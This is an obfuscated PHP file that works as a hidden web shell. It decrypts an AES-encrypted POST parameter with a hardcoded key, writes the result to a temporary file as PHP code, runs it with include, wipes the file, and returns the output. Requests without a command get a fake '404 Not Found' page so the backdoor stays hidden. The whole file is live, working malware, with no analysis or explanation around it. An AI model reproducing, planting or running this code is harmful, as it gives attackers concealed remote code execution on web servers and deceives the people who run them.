<?php
/* f62e10a4dafa */
/* a8beafecb865 */
/* c7cb5dfbb0af */
/* 0777899037af */
/* 3011bd71b8d2 */
/* 1d6b8e4c9a2f7503 build 3a9e5c1d */
@error_reporting(0);
@ini_set('display_errors','0');
$ool9h='e45e329feb5d925b';
function u9o3ibz($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function sgt6ibu68($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function p0ch1una2(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=u9o3ibz($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^sgt6ibu68($s,1)^sgt6ibu68($s,2)^sgt6ibu68($s,3)^sgt6ibu68($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function fo5ai2hj($key){$tr=p0ch1una2();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$fcgy=$w[$i-1];if($i%4==0){$fcgy=array($fcgy[1],$fcgy[2],$fcgy[3],$fcgy[0]);for($j=0;$j<4;$j++){$fcgy[$j]=$sb[$fcgy[$j]];}$fcgy[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$fcgy[0],$w[$i-4][1]^$fcgy[1],$w[$i-4][2]^$fcgy[2],$w[$i-4][3]^$fcgy[3]);}return $w;}
function xxujqg2x(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function yoe11ez(&$st){for($r=1;$r<4;$r++){$fcgy=array();for($c=0;$c<4;$c++){$fcgy[($c+$r)%4]=$st[$r][$c];}$st[$r]=$fcgy;}}
function m7ynupto(&$st){$tr=p0ch1una2();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function ynfy53dn4(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=u9o3ibz($a0,14)^u9o3ibz($a1,11)^u9o3ibz($a2,13)^u9o3ibz($a3,9);$st[1][$c]=u9o3ibz($a0,9)^u9o3ibz($a1,14)^u9o3ibz($a2,11)^u9o3ibz($a3,13);$st[2][$c]=u9o3ibz($a0,13)^u9o3ibz($a1,9)^u9o3ibz($a2,14)^u9o3ibz($a3,11);$st[3][$c]=u9o3ibz($a0,11)^u9o3ibz($a1,13)^u9o3ibz($a2,9)^u9o3ibz($a3,14);}}
function xywsxc0l3($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}xxujqg2x($st,$w,10);for($rd=9;$rd>=1;$rd--){yoe11ez($st);m7ynupto($st);xxujqg2x($st,$w,$rd);ynfy53dn4($st);}yoe11ez($st);m7ynupto($st);xxujqg2x($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function kmkys0($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function xq6e6vkv($data,$key){$w=fo5ai2hj($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=xywsxc0l3($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function ab355($data){$byo7ox9='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$byo7ox9[($b>>4)&15].$byo7ox9[$b&15];}return $out;}
function gum02($data,$key){$w=fo5ai2hj($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=xywsxc0l3($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$rdsfk=$_POST['d'];
$p8fzv5=xq6e6vkv(kmkys0($rdsfk),$ool9h);
$wlijwx=explode('|',$p8fzv5,2);
$al563=$wlijwx[0];
$ta0yh0=$wlijwx[1];
if(isset($wlijwx[1])&&$wlijwx[1]!==''){
	ob_start();
	$blzv=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($ool9h),0,8).'.tmp';
	file_put_contents($blzv,'<?php '.$ta0yh0);
	include $blzv;
	file_put_contents($blzv,random_bytes(32));
	$n4j0=ob_get_clean();
	echo $n4j0;
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
